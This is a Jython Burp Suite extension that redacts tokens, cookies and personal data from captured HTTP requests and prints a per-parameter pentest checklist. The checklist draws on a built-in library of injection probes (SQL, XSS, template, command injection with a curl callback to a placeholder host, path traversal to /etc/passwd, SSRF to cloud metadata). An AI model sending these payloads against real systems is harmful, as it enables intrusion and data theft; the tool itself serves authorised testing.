from burp import IBurpExtender, IContextMenuFactory, ITab
from javax.swing import (JMenuItem, JPanel, JLabel, JCheckBox, JButton,
                         JTextArea, JScrollPane, BorderFactory, Box)
from javax.swing import BoxLayout as SwingBoxLayout
from java.awt import BorderLayout, Font
import re

try:
    import json as jsonlib
except ImportError:
    jsonlib = None

REDACTION = "[REDACTED]"

PARAM_TYPE_NAMES = {
    0: "URL query", 1: "Body (form)", 2: "Cookie",
    3: "XML", 4: "XML attr", 5: "Multipart attr", 6: "JSON",
}

# Headers whose entire value is an auth token / secret -> redact the value
SENSITIVE_HEADERS = set([
    "authorization", "proxy-authorization", "authentication",
    "x-api-key", "api-key", "apikey", "x-apikey",
    "x-auth-token", "x-access-token", "x-session-token", "x-csrf-token",
    "x-xsrf-token", "x-amz-security-token", "x-goog-api-key",
    "cookie", "set-cookie",
])

# Parameter / JSON-key names that hold secrets or PII -> redact the value,
# keep the name (the name is a useful insertion point for the checklist).
SENSITIVE_PARAM_KEYWORDS = [
    "password", "passwd", "pwd", "secret", "client_secret",
    "token", "access_token", "refresh_token", "id_token", "auth",
    "api_key", "apikey", "apptoken", "key", "signature", "sig",
    "sessionid", "session", "sid", "jsessionid", "phpsessid", "csrf", "xsrf",
    "otp", "pin", "cvv", "cvc", "card", "cardnumber", "iban", "account",
    "ssn", "nationalid", "passport", "license",
    "email", "e-mail", "mail", "phone", "mobile", "tel", "fax",
    "dob", "birth", "firstname", "lastname", "fullname", "surname",
    "givenname", "name", "username", "user",
    "address", "addr", "street", "zip", "zipcode", "postcode", "postal",
    "city", "state", "country", "latitude", "longitude", "geo", "location",
]


def _red(_m):
    return REDACTION


def _red_scheme(m):
    # keep the auth scheme / key name, redact the secret after it
    return "%s %s" % (m.group(1), REDACTION)


# (pattern, replacement) pairs applied in order. Token-like and structured
# patterns run first; loose numeric patterns (zip/phone) run last.
PII_RULES = [
    # JSON Web Token
    (re.compile(r'eyJ[A-Za-z0-9_\-]{5,}\.[A-Za-z0-9_\-]{5,}\.[A-Za-z0-9_\-]{5,}'), _red),
    # Bearer / Basic / token: <secret>  (keep the scheme word)
    (re.compile(r'(?i)\b(bearer|basic|token|apikey|api[_-]?key)\b[=:\s]+[A-Za-z0-9._\-=/+]{6,}'), _red_scheme),
    # well-known secret key formats
    (re.compile(r'\bAKIA[0-9A-Z]{16}\b'), _red),                       # AWS access key id
    (re.compile(r'\bAIza[0-9A-Za-z_\-]{35}\b'), _red),                 # Google API key
    (re.compile(r'\bsk_(?:live|test)_[0-9A-Za-z]{8,}\b'), _red),       # Stripe secret key
    (re.compile(r'\bgh[opsur]_[0-9A-Za-z]{20,}\b'), _red),             # GitHub token
    (re.compile(r'\bxox[baprs]-[0-9A-Za-z\-]{8,}\b'), _red),           # Slack token
    # email address
    (re.compile(r'[A-Za-z0-9._%+\-]+@[A-Za-z0-9.\-]+\.[A-Za-z]{2,}'), _red),
    # street address (number + street + type word)
    (re.compile(r'(?i)\b\d{1,6}\s+(?:[A-Za-z0-9.\'\-]+\s+){0,4}'
                r'(?:street|st|avenue|ave|road|rd|boulevard|blvd|lane|ln|drive|dr|'
                r'court|ct|way|terrace|ter|place|pl|square|sq|highway|hwy|'
                r'parkway|pkwy|close|crescent|cres)\b\.?'), _red),
    # UK postcode
    (re.compile(r'(?i)\b[A-Z]{1,2}\d[A-Z\d]?\s*\d[A-Z]{2}\b'), _red),
    # US SSN
    (re.compile(r'\b\d{3}-\d{2}-\d{4}\b'), _red),
    # credit-card-like run of 13-19 digits
    (re.compile(r'\b(?:\d[ \-]?){13,19}\b'), _red),
    # phone number (intl / US)
    (re.compile(r'\b(?:\+?\d{1,3}[-.\s]?)?\(?\d{3}\)?[-.\s]?\d{3}[-.\s]?\d{4}\b'), _red),
    # US ZIP
    (re.compile(r'\b\d{5}(?:-\d{4})?\b'), _red),
    # long hex (hashes / api keys)
    (re.compile(r'\b[0-9a-fA-F]{32,}\b'), _red),
    # long base64-ish blobs (session blobs / viewstate / keys)
    (re.compile(r'\b[A-Za-z0-9+/]{40,}={0,2}\b'), _red),
]


def key_is_sensitive(name):
    n = name.lower()
    for kw in SENSITIVE_PARAM_KEYWORDS:
        if kw in n:
            return True
    return False


# --------------------------------------------------------------------------
# Injection payload library (standard detection payloads for AUTHORISED
# testing). Benign/PoC level only - no destructive statements. Some are active
# (time delays, pings, metadata fetch) so run them deliberately, in scope.
# --------------------------------------------------------------------------
CATEGORY_PAYLOADS = {
    "SQLi": {
        "basic": ["'", "\"", "' OR '1'='1", "1 OR 1=1", "')-- -"],
        "advanced": ["' AND 1=1-- -   /  ' AND 1=2-- -   (boolean)",
                     "' OR SLEEP(5)-- -   (MySQL time)",
                     "1); WAITFOR DELAY '0:0:5'-- -   (MSSQL time)",
                     "' UNION SELECT NULL,NULL-- -   (column count)",
                     "' AND 1=CAST((SELECT @@version) AS int)-- -   (error)"],
    },
    "XSS": {
        "basic": ["<script>alert(1)</script>", "\"><img src=x onerror=alert(1)>",
                  "'\"><svg onload=alert(1)>"],
        "advanced": ["javascript:alert(document.domain)",
                     "\"><svg/onload=confirm(document.domain)>",
                     "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNclick=alert() )//   (polyglot)",
                     "{{constructor.constructor('alert(1)')()}}   (client template)"],
    },
    "SSTI": {
        "basic": ["{{7*7}}", "${7*7}", "#{7*7}", "<%= 7*7 %>"],
        "advanced": ["{{7*'7'}}   (Jinja2 -> 7777777)",
                     "${{7*7}}   /  *{7*7}   (Spring/Thymeleaf)",
                     "{{config.items()}}   (Flask config leak)",
                     "{{''.__class__.__mro__[1].__subclasses__()}}   (Python sandbox probe)"],
    },
    "Command injection": {
        "basic": [";id", "|id", "&&id", "`id`", "$(id)"],
        "advanced": ["; sleep 5   /  & ping -c 3 127.0.0.1   (blind/time)",
                     "$(sleep 5)   /  `sleep 5`",
                     "%0aid   (newline-separated)",
                     "|| curl http://YOUR-COLLAB/   (OOB callback)"],
    },
    "Path traversal / LFI": {
        "basic": ["../../../../etc/passwd", "..\\..\\..\\windows\\win.ini", "/etc/passwd"],
        "advanced": ["....//....//....//etc/passwd   (filter bypass)",
                     "%2e%2e%2f%2e%2e%2fetc%2fpasswd   (url-encoded)",
                     "..%252f..%252fetc/passwd   (double-encoded)",
                     "php://filter/convert.base64-encode/resource=index   (PHP wrapper)"],
    },
    "SSRF": {
        "basic": ["http://127.0.0.1/", "http://localhost/"],
        "advanced": ["http://169.254.169.254/latest/meta-data/   (cloud metadata)",
                     "http://[::1]/   /  http://2130706433/   (IPv6 / decimal IP)",
                     "file:///etc/passwd",
                     "http://target.com@YOUR-COLLAB/   (OOB)"],
    },
    "Open redirect": {
        "basic": ["//evil.example", "https://evil.example"],
        "advanced": ["/\\evil.example", "https:evil.example", "////evil.example",
                     "https://target.com@evil.example"],
    },
    "IDOR / access control": {
        "basic": ["<id-1>", "<id+1>", "<another-user's-id>"],
        "advanced": ["negative / 0 / very-large id",
                     "id[]=<a>&id[]=<b>   (array)",
                     "swap role/owner field while keeping your session",
                     "replay same call with a lower-privileged session"],
    },
    "NoSQL injection": {
        "basic": ["' || '1'=='1", "{\"$ne\":null}"],
        "advanced": ["{\"$gt\":\"\"}",
                     "{\"username\":{\"$ne\":null},\"password\":{\"$ne\":null}}",
                     "{\"$where\":\"sleep(5)\"}   (time-based)"],
    },
    "XXE": {
        "basic": ["<!DOCTYPE t [<!ENTITY x \"xxe-test\">]><r>&x;</r>"],
        "advanced": ["external entity -> file:///etc/passwd",
                     "external entity -> http://YOUR-COLLAB/   (OOB)",
                     "parameter entity / billion-laughs (DoS - avoid on prod)"],
    },
    "LDAP injection": {
        "basic": ["*", "*)(uid=*", "admin)(&)"],
        "advanced": ["*)(|(uid=*))", "*))%00"],
    },
    "CRLF / header injection": {
        "basic": ["%0d%0aSet-Cookie:crlf=1"],
        "advanced": ["%0d%0aLocation:https://evil.example",
                     "%0d%0a%0d%0a<html>injected</html>   (response split)"],
    },
}

# keyword -> extra categories (SQLi + XSS are added to every text input anyway)
NAME_CATEGORY_HINTS = [
    (["url", "uri", "link", "redirect", "return", "next", "dest", "continue",
      "callback", "image", "img", "feed", "site", "domain", "host", "proxy",
      "fetch", "load", "open", "ref"], ["SSRF", "Open redirect"]),
    (["file", "path", "filename", "doc", "page", "include", "dir", "folder",
      "download", "template_file", "load"], ["Path traversal / LFI"]),
    (["cmd", "exec", "command", "run", "ping", "ip", "action", "func", "do",
      "shell"], ["Command injection"]),
    (["template", "tpl", "view", "theme", "lang", "locale", "render"], ["SSTI"]),
    (["id", "uid", "user", "account", "order", "invoice", "num", "pid",
      "object", "record"], ["IDOR / access control"]),
    (["login", "username", "password", "auth", "user"], ["NoSQL injection",
                                                          "LDAP injection"]),
    (["email", "mail", "subject", "header", "referer", "from", "to"],
     ["CRLF / header injection"]),
]


def categories_for(name, ptype):
    """Pick the injection categories worth trying at this insertion point."""
    cats = []

    def add(c):
        if c not in cats:
            cats.append(c)

    n = (name or "").lower()
    # structural hints from the parameter location
    if ptype in (0, 1, 6, 2):   # URL, body, JSON, cookie -> text-ish inputs
        add("SQLi")
        add("XSS")
    if ptype == 6:              # JSON
        add("NoSQL injection")
    if ptype in (3, 4):         # XML / XML attr
        add("XXE")
        add("SQLi")
    # name-based hints
    for keywords, extra in NAME_CATEGORY_HINTS:
        for kw in keywords:
            if kw in n:
                for c in extra:
                    add(c)
                break
    # always worth a template probe on reflected text fields
    if ptype in (0, 1) and ("SSTI" not in cats):
        add("SSTI")
    return cats[:5]


def redact_pii_values(text):
    """Apply every PII rule to a chunk of text. Returns (text, count)."""
    total = [0]

    def wrap(fn):
        def _f(m):
            total[0] += 1
            return fn(m)
        return _f

    for pat, repl in PII_RULES:
        text = pat.sub(wrap(repl), text)
    return text, total[0]


class RedactionResult(object):
    def __init__(self):
        self.header_hits = 0
        self.param_hits = 0
        self.pii_hits = 0

    def total(self):
        return self.header_hits + self.param_hits + self.pii_hits


class SimpleTab(ITab):
    """A second Burp tab that just hosts a component."""
    def __init__(self, caption, component):
        self._caption = caption
        self._component = component

    def getTabCaption(self):
        return self._caption

    def getUiComponent(self):
        return self._component


class BurpExtender(IBurpExtender, IContextMenuFactory, ITab):

    # ---- lifecycle -------------------------------------------------------
    def registerExtenderCallbacks(self, callbacks):
        self._callbacks = callbacks
        self._helpers = callbacks.getHelpers()
        callbacks.setExtensionName("PII Redaction")

        self._redact_tokens = self._load_bool("pii_redact_tokens", True)
        self._redact_pii = self._load_bool("pii_redact_pii", True)
        self._with_payloads = self._load_bool("pii_with_payloads", True)

        self._invocation = None
        self._build_ui()
        self._build_checklist_tab()
        callbacks.registerContextMenuFactory(self)
        callbacks.addSuiteTab(self)
        callbacks.addSuiteTab(SimpleTab("PII Checklist", self._checklist_panel))
        self._log("PII Redaction loaded. Redacted requests go to a named Repeater "
                  "tab; the checklist collects in the 'PII Checklist' tab.")
        return

    def _load_bool(self, k, default):
        v = self._callbacks.loadExtensionSetting(k)
        if v is None:
            return default
        return v == "1"

    def _log(self, msg):
        try:
            self._callbacks.printOutput(msg)
        except Exception:
            pass

    # ---- context menu ----------------------------------------------------
    def createMenuItems(self, invocation):
        ctx = invocation.getToolFlag()
        if ctx not in (self._callbacks.TOOL_PROXY, self._callbacks.TOOL_REPEATER):
            return None
        if not invocation.getSelectedMessages():
            return None
        self._invocation = invocation
        return [JMenuItem("PII redaction", actionPerformed=self._on_click)]

    def _on_click(self, event):
        invocation = self._invocation
        if invocation is None:
            return
        msgs = invocation.getSelectedMessages()
        if not msgs:
            return
        sent = 0
        for msg in msgs:
            try:
                checklist, redacted_bytes, host, port, https, caption = \
                    self._process_message(msg)
                if redacted_bytes is not None:
                    self._callbacks.sendToRepeater(host, port, https,
                                                   redacted_bytes, caption)
                    sent += 1
                    self._add_to_checklist(checklist)
                    self._log(checklist)
            except Exception as e:
                self._log("Error redacting a message: %s" % str(e))
        self._status.setText("Sent %d redacted request(s) to Repeater. "
                             "See the 'PII Checklist' tab." % sent)

    # ---- core processing -------------------------------------------------
    def _process_message(self, msg):
        raw = self._helpers.bytesToString(msg.getRequest())
        info = self._helpers.analyzeRequest(msg)
        method = info.getMethod()
        url = info.getUrl()
        params = info.getParameters()

        host_name, port, https, host_label = "", 0, False, ""
        try:
            svc = msg.getHttpService()
            host_name = svc.getHost()
            port = svc.getPort()
            https = (svc.getProtocol() == "https")
            host_label = "%s://%s:%d" % (svc.getProtocol(), host_name, port)
        except Exception:
            host_label = str(url.getHost()) if url else ""

        result = RedactionResult()
        redacted = self._redact_request(raw, params, result)

        redacted_bytes = self._to_bytes_fixed(redacted)
        if redacted_bytes is not None:
            redacted = self._helpers.bytesToString(redacted_bytes)

        path = url.getPath() if url else "/"
        caption = path if path else "/"

        checklist = self._format_checklist(method, url, host_label, params, result)
        return checklist, redacted_bytes, host_name, port, https, caption

    def _redact_request(self, raw, params, result):
        sep = "\r\n\r\n"
        idx = raw.find(sep)
        if idx == -1:
            sep = "\n\n"
            idx = raw.find(sep)
        if idx == -1:
            head, body = raw, ""
        else:
            head, body = raw[:idx], raw[idx + len(sep):]

        head_lines = head.split("\n")
        first_line = head_lines[0] if head_lines else ""
        header_block = "\n".join(head_lines[1:]) if len(head_lines) > 1 else ""

        # 1) auth headers + cookies
        header_block = self._redact_headers(header_block, result)
        # 2) sensitive-named params (query + body + cookies), by exact value
        first_line = self._redact_named_params_in_text(first_line, params, result)
        header_block = self._redact_named_params_in_text(header_block, params, result)
        body = self._redact_named_params_in_text(body, params, result)
        # 3) JSON body: redact by key as well
        body = self._redact_json_body(body, result)
        # 4) value-based PII sweep. Request line: query string only, so the
        #    method/path stay intact and the request still routes.
        if self._redact_pii:
            first_line = self._sweep_first_line(first_line, result)
            header_block = self._sweep_headers(header_block, result)
            body, n = redact_pii_values(body)
            result.pii_hits += n

        head_out = first_line
        if header_block:
            head_out = first_line + "\n" + header_block
        if body != "":
            return head_out + "\r\n\r\n" + body
        return head_out + "\r\n\r\n"

    def _redact_headers(self, header_block, result):
        if not self._redact_tokens or header_block == "":
            return header_block
        out = []
        for line in header_block.split("\n"):
            raw_line = line.rstrip("\r")
            if ":" not in raw_line:
                out.append(line)
                continue
            name, _, value = raw_line.partition(":")
            lname = name.strip().lower()
            if lname in ("cookie", "set-cookie"):
                out.append(name + ":" + self._redact_cookie(value))
                result.header_hits += 1
            elif lname in SENSITIVE_HEADERS:
                out.append("%s: %s" % (name.strip(), REDACTION))
                result.header_hits += 1
            else:
                out.append(line)
        return "\n".join(out)

    def _redact_cookie(self, value):
        parts = value.split(";")
        out = []
        for p in parts:
            if "=" in p:
                cname, _, cval = p.partition("=")
                if cval.strip():
                    out.append(" %s=%s" % (cname.strip(), REDACTION))
                else:
                    out.append(p)
            else:
                out.append(p)
        return ";".join(out)

    def _redact_json_body(self, body, result):
        if not self._redact_tokens or body.strip() == "" or jsonlib is None:
            return body
        s = body.lstrip()
        if not (s.startswith("{") or s.startswith("[")):
            return body
        try:
            obj = jsonlib.loads(body)
            obj = self._walk_json(obj, result)
            return jsonlib.dumps(obj, indent=2)
        except Exception:
            return body

    def _walk_json(self, obj, result):
        if isinstance(obj, dict):
            new = {}
            for k, v in obj.items():
                if key_is_sensitive(k):
                    new[k] = REDACTION
                    result.param_hits += 1
                else:
                    new[k] = self._walk_json(v, result)
            return new
        if isinstance(obj, list):
            return [self._walk_json(v, result) for v in obj]
        return obj

    def _redact_named_params_in_text(self, text, params, result):
        if not self._redact_tokens or text == "":
            return text
        for p in params:
            if p.getType() not in (0, 1, 2):  # URL, BODY, COOKIE
                continue
            name = p.getName()
            if not key_is_sensitive(name):
                continue
            value = p.getValue()
            if not value:
                continue
            pattern = re.compile(re.escape(name) + r'=' + re.escape(value))
            new_text, n = pattern.subn(name + "=" + REDACTION, text)
            if n:
                text = new_text
                result.param_hits += n
        return text

    def _sweep_first_line(self, line, result):
        parts = line.split(" ")
        if len(parts) >= 2 and "?" in parts[1]:
            path, q = parts[1].split("?", 1)
            q2, n = redact_pii_values(q)
            if n:
                parts[1] = path + "?" + q2
                result.pii_hits += n
        return " ".join(parts)

    def _sweep_headers(self, header_block, result):
        if header_block == "":
            return header_block
        out = []
        for line in header_block.split("\n"):
            # leave Host untouched so the request still routes
            if line.strip().lower().startswith("host:"):
                out.append(line)
                continue
            new_line, n = redact_pii_values(line)
            if n:
                result.pii_hits += n
            out.append(new_line)
        return "\n".join(out)

    def _to_bytes_fixed(self, text):
        """Rebuild request bytes with a corrected Content-Length."""
        try:
            sep = "\r\n\r\n"
            idx = text.find(sep)
            if idx == -1:
                sep = "\n\n"
                idx = text.find(sep)
            if idx == -1:
                head, body = text, ""
            else:
                head, body = text[:idx], text[idx + len(sep):]
            headers = [ln.rstrip("\r") for ln in head.split("\n") if ln.strip() != ""]
            return self._helpers.buildHttpMessage(headers, self._helpers.stringToBytes(body))
        except Exception as e:
            self._log("Could not rebuild request bytes: %s" % str(e))
            return None

    # ---- checklist (printed to Output tab, not stored) -------------------
    def _format_checklist(self, method, url, host_label, params, result):
        path = url.getPath() if url else ""
        lines = []
        lines.append("=" * 68)
        lines.append("PII redaction -> Repeater")
        lines.append("Target   : %s" % host_label)
        lines.append("Endpoint : %s %s" % (method, path))
        lines.append("Redactions: %d (headers:%d params:%d pii:%d)" % (
            result.total(), result.header_hits, result.param_hits, result.pii_hits))
        lines.append("Insertion-point checklist (%s %s):" % (method, path))
        if params:
            for p in params:
                ptype = PARAM_TYPE_NAMES.get(p.getType(), "other")
                mark = "redacted" if key_is_sensitive(p.getName()) else "ok to vary"
                lines.append("  [ ] %-26s | %-12s | %s" % (p.getName(), ptype, mark))
                if self._with_payloads:
                    for cat in categories_for(p.getName(), p.getType()):
                        pl = CATEGORY_PAYLOADS.get(cat)
                        if not pl:
                            continue
                        lines.append("        %s" % cat)
                        lines.append("          basic: " + "   ".join(pl["basic"]))
                        for a in pl["advanced"]:
                            lines.append("          adv  : " + a)
        else:
            lines.append("  [ ] (no parsed parameters - check raw body/path manually)")
        if self._with_payloads:
            lines.append("-" * 68)
            lines.append("Endpoint-level checks: method tampering (GET<->POST, PUT/DELETE),")
            lines.append("  remove/alter auth header, force-browse without session, content-type")
            lines.append("  swap (json<->form), and replay with a lower-privileged role.")
            lines.append("Payloads are for AUTHORISED testing only; time-delay/ping/metadata")
            lines.append("  payloads are active - run them deliberately and in scope.")
        lines.append("=" * 68)
        return "\n".join(lines)

    # ---- settings UI (ITab) ---------------------------------------------
    def _build_ui(self):
        panel = JPanel(BorderLayout())
        inner = JPanel()
        inner.setLayout(SwingBoxLayout(inner, SwingBoxLayout.Y_AXIS))
        inner.setBorder(BorderFactory.createEmptyBorder(12, 12, 12, 12))

        title = JLabel("PII Redaction")
        title.setFont(Font("SansSerif", Font.BOLD, 16))
        inner.add(title)
        inner.add(Box.createVerticalStrut(4))
        inner.add(JLabel("Right-click a request in Repeater or Proxy and choose "
                         "\"PII redaction\"."))
        inner.add(JLabel("The cleaned request is sent to a Repeater tab; a checklist "
                         "prints to the Output tab. Nothing is saved to disk."))
        inner.add(Box.createVerticalStrut(12))

        self._cb_tokens = JCheckBox("Redact auth tokens, cookies & secret-named parameters",
                                    self._redact_tokens, actionPerformed=self._save_toggles)
        self._cb_pii = JCheckBox("Redact PII values (emails, phones, SSN, cards, "
                                 "addresses, postcodes, keys)",
                                 self._redact_pii, actionPerformed=self._save_toggles)
        self._cb_payloads = JCheckBox("Add basic + advanced injection payloads per "
                                      "insertion point (authorised testing only)",
                                      self._with_payloads, actionPerformed=self._save_toggles)
        inner.add(self._cb_tokens)
        inner.add(self._cb_pii)
        inner.add(self._cb_payloads)
        inner.add(Box.createVerticalStrut(10))

        self._status = JLabel(" ")
        inner.add(self._status)

        panel.add(inner, BorderLayout.NORTH)
        self._ui = panel

    # ---- checklist collection tab ---------------------------------------
    def _build_checklist_tab(self):
        panel = JPanel(BorderLayout())
        bar = JPanel()
        bar.setLayout(SwingBoxLayout(bar, SwingBoxLayout.X_AXIS))
        bar.setBorder(BorderFactory.createEmptyBorder(6, 6, 6, 6))
        bar.add(JLabel("Collected endpoint checklists (newest on top). "
                       "Select text to copy."))
        bar.add(Box.createHorizontalGlue())
        bar.add(JButton("Clear", actionPerformed=self._clear_checklist))

        self._checklist_area = JTextArea()
        self._checklist_area.setEditable(False)
        self._checklist_area.setFont(Font("Monospaced", Font.PLAIN, 12))
        self._checklist_area.setLineWrap(False)

        panel.add(bar, BorderLayout.NORTH)
        panel.add(JScrollPane(self._checklist_area), BorderLayout.CENTER)
        self._checklist_panel = panel

    def _add_to_checklist(self, text):
        try:
            existing = self._checklist_area.getText()
            self._checklist_area.setText(text + "\n\n" + existing)
            self._checklist_area.setCaretPosition(0)
        except Exception as e:
            self._log("Could not update checklist tab: %s" % str(e))

    def _clear_checklist(self, event):
        self._checklist_area.setText("")

    def _save_toggles(self, event):
        self._redact_tokens = self._cb_tokens.isSelected()
        self._redact_pii = self._cb_pii.isSelected()
        self._with_payloads = self._cb_payloads.isSelected()
        self._callbacks.saveExtensionSetting("pii_redact_tokens", "1" if self._redact_tokens else "0")
        self._callbacks.saveExtensionSetting("pii_redact_pii", "1" if self._redact_pii else "0")
        self._callbacks.saveExtensionSetting("pii_with_payloads", "1" if self._with_payloads else "0")
        self._status.setText("Settings saved.")

    def getTabCaption(self):
        return "PII Redaction"

    def getUiComponent(self):
        return self._ui
